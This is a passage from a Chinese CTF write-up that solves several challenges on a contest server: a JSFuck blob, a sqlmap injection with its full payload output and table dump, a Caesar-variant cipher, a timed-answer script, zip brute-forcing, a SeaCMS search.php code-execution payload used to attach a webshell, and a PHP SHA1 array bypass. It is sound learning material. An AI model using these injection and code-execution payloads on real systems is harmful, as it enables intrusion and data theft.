[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]((!![]+[])[+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+([][[]]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+!+[]]+(+[![]]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+!+[]]]+(!![]+[])[!+[]+!+[]+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(![]+[])[+!+[]]+(+(!+[]+!+[]+[+!+[]]+[+!+[]]))[(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+(+![]+([]+[])[([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([![]]+[][[]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(+![]+[![]]+([]+[])[([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]])[!+[]+!+[]+[+[]]]](!+[]+!+[]+!+[]+[+!+[]])[+!+[]]+(!![]+[])[!+[]+!+[]+!+[]])()(([]+[])[([![]]+[][[]])[+!+[]+[+[]]]+(!![]+[])[+[]]+(![]+[])[+!+[]]+(![]+[])[!+[]+!+[]]+([![]]+[][[]])[+!+[]+[+[]]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(![]+[])[!+[]+!+[]+!+[]]]()[+[]])[+[]]+[!+[]+!+[]+!+[]+!+[]+!+[]+!+[]+!+[]]+([][[]]+[])[!+[]+!+[]])
```

打开Google控制台，解个码得到flag{sdf465454dfgert32}

## 土肥原贤二 ##

打开网址看了一眼有个表单，大概是sql注入

用sqlmap先跑一下（直接用kali或者Windows安装一下sqlmap都可以）

输入命令:

```
Python sqlmap.py -u "http://47.103.43.235:81/quest/web/a/index.php" --tables
```

得到：

```
[*] starting @ 18:24:02 /2019-03-30/

[18:24:02] [INFO] resuming back-end DBMS 'mysql'
[18:24:02] [INFO] testing connection to the target URL
[18:24:02] [INFO] testing if the target URL content is stable
[18:24:03] [INFO] target URL content is stable
[18:24:03] [CRITICAL] no parameter(s) found for testing in the provided data (e.g. GET parameter 'id' in 'www.site.com/index.php?id=1')
```

接着：

```
Python sqlmap.py -u "http://47.103.43.235:81/quest/web/a/index.php?gid=1" --tables
```

得到

```
[*] starting @ 18:24:22 /2019-03-30/

[18:24:22] [INFO] resuming back-end DBMS 'mysql'
[18:24:22] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: gid (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: gid=1' AND 5841=5841 AND 'IQkf'='IQkf

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: gid=1' AND (SELECT 3297 FROM(SELECT COUNT(*),CONCAT(0x71767a6271,(SELECT (ELT(3297=3297,1))),0x7171766a71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND 'vTkR'='vTkR

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind
    Payload: gid=1' AND SLEEP(5) AND 'uSxO'='uSxO

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: gid=1' UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x71767a6271,0x4d664174497059566d7145726f555145674953547350684f654d746b4d6d715a63695a7645595275,0x7171766a71)-- sPBV
---
[18:24:22] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0
[18:24:22] [INFO] fetching database names
[18:24:22] [INFO] fetching tables for databases: 'information_schema, luozhen'
Database: luozhen
[2 tables]
+---------------------------------------+
| flag                                  |
| goods                                 |
+---------------------------------------+

Database: information_schema
[61 tables]
+---------------------------------------+
| CHARACTER_SETS                        |
| COLLATIONS                            |
| COLLATION_CHARACTER_SET_APPLICABILITY |
| COLUMNS                               |
| COLUMN_PRIVILEGES                     |
| ENGINES                               |
| EVENTS                                |
| FILES                                 |
| GLOBAL_STATUS                         |
| GLOBAL_VARIABLES                      |
| INNODB_BUFFER_PAGE                    |
| INNODB_BUFFER_PAGE_LRU                |
| INNODB_BUFFER_POOL_STATS              |
| INNODB_CMP                            |
| INNODB_CMPMEM                         |
| INNODB_CMPMEM_RESET                   |
| INNODB_CMP_PER_INDEX                  |
| INNODB_CMP_PER_INDEX_RESET            |
| INNODB_CMP_RESET                      |
| INNODB_FT_BEING_DELETED               |
| INNODB_FT_CONFIG                      |
| INNODB_FT_DEFAULT_STOPWORD            |
| INNODB_FT_DELETED                     |
| INNODB_FT_INDEX_CACHE                 |
| INNODB_FT_INDEX_TABLE                 |
| INNODB_LOCKS                          |
| INNODB_LOCK_WAITS                     |
| INNODB_METRICS                        |
| INNODB_SYS_COLUMNS                    |
| INNODB_SYS_DATAFILES                  |
| INNODB_SYS_FIELDS                     |
| INNODB_SYS_FOREIGN                    |
| INNODB_SYS_FOREIGN_COLS               |
| INNODB_SYS_INDEXES                    |
| INNODB_SYS_TABLES                     |
| INNODB_SYS_TABLESPACES                |
| INNODB_SYS_TABLESTATS                 |
| INNODB_SYS_VIRTUAL                    |
| INNODB_TEMP_TABLE_INFO                |
| INNODB_TRX                            |
| KEY_COLUMN_USAGE                      |
| OPTIMIZER_TRACE                       |
| PARAMETERS                            |
| PARTITIONS                            |
| PLUGINS                               |
| PROCESSLIST                           |
| PROFILING                             |
| REFERENTIAL_CONSTRAINTS               |
| ROUTINES                              |
| SCHEMATA                              |
| SCHEMA_PRIVILEGES                     |
| SESSION_STATUS                        |
| SESSION_VARIABLES                     |
| STATISTICS                            |
| TABLES                                |
| TABLESPACES                           |
| TABLE_CONSTRAINTS                     |
| TABLE_PRIVILEGES                      |
| TRIGGERS                              |
| USER_PRIVILEGES                       |
| VIEWS                                 |
+---------------------------------------+
```

看到表格中有一个flag

输入：

```
Python sqlmap.py -u "http://47.103.43.235:81/quest/web/a/index.php?gid=1" --dump -T flag
```

得到：

```
[*] starting @ 18:24:40 /2019-03-30/

[18:24:40] [INFO] resuming back-end DBMS 'mysql'
[18:24:40] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: gid (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: gid=1' AND 5841=5841 AND 'IQkf'='IQkf

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: gid=1' AND (SELECT 3297 FROM(SELECT COUNT(*),CONCAT(0x71767a6271,(SELECT (ELT(3297=3297,1))),0x7171766a71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a) AND 'vTkR'='vTkR

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind
    Payload: gid=1' AND SLEEP(5) AND 'uSxO'='uSxO

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: gid=1' UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x71767a6271,0x4d664174497059566d7145726f555145674953547350684f654d746b4d6d715a63695a7645595275,0x7171766a71)-- sPBV
---
[18:24:40] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.0
[18:24:40] [WARNING] missing database parameter. sqlmap is going to use the current database to enumerate table(s) entries
[18:24:40] [INFO] fetching current database
[18:24:40] [INFO] fetching columns for table 'flag' in database 'luozhen'
[18:24:40] [INFO] fetching entries for table 'flag' in database 'luozhen'
Database: luozhen
Table: flag
[1 entry]
+----+---------------+
| id | flag          |
+----+---------------+
| 1  | 20_welcome_19 |
+----+---------------+

```

得到flag{20_welcome_19}



## 潘汉年 ##

你能解开这段密文吗？

Tips：flag格式为 flag{xxx} 

bg[`sZ*Zg'dPfP`VM_SXVd

一开始以为是栅栏密码，结果并不是hhh

尝试用ASCII码转换一下

得到这串字符的ASCII码98 103 91 96 115 90 42 90 103 39 100 80 102 80 96 86 77 95 83 88 86 100

比对了一下“flag{”的ASCII，发现有规律，是个等差数列orz！

从4开始一次递增1

flag{的ASCII码是102 108 097 103  123

按照规律解得后面的数字 99  52 101 115 52 114 95 118  97 114  105 97 116 105  110 125

再转回字符串得flag{c4es4r_variation}

## 戴星炳 ##

47.103.43.235:82/web/a/index.php

题目要求两秒内算出答案，只能用一个脚本啦

```
#!/usr/bin/python

import requests

re=requests.get("http://47.103.43.235:82/web/a/index.php")
a = re.text
b=a[40:98]
print b
p=eval(b)
print p
r=requests.post("http://47.103.43.235:82/web/a/index.php",data={"result":p})
print r.text

```

运行一下得到flag

## 大美晚报 ##

扫了一下二维码，小熊猫摘下了耳机发现事情并没有那么简单。

把图片换成txt的得到一个提示：管理员使用了自己的账号加密

再把后缀换成zip，不出意外的发现是个加密压缩包，接着用Ziperello纯数字爆破得到一个key.txt文件，打开即得flag{flag{d6@YX$_m^aa0}

## 作战计划 ##

http://47.103.43.235:84

百度了一下海洋cms

[blog](https://www.jianshu.com/p/ebf156afda49)竟然发现了一个漏洞。

```
/search.php

searchtype=5&searchword={if{searchpage:year}&year=:e{searchpage:area}}&area=v{searchpage:letter}&letter=al{searchpage:lang}&yuyan=(join{searchpage:jq}&jq=($_P{searchpage:ver}&&ver=OST[9]))&9[]=ph&9[]=pinfo();
```

传入进去之后连上菜刀

在根目录下就可以找到flag。

## 池步洲 ##

47.103.43.235:82/web/b/index.php

打开之后它的title是break the sha，于是继续百度。看到了sha碰撞，尝试将index.php改为index.phps 得到一个文件

```
<?php
error_reporting(0);
flag = '********';
if (isset(POST['name']) and isset($POST['password'])){
	if (_POST['name'] == POST['password'])
		print 'name and password must be diffirent';
	else if (sha1($POST['name']) === sha1(_POST['password']))
		die(flag);
	else print 'invalid password';
}
?>
```

发现是一个sha1验证。

sha1函数的作用是计算字符串的SHA -1散列，默认的传入参数类型是字符串型。

使用burpsuite抓一个空的post包

接着改一下包name[]=1&&password[]=5

然后得到flag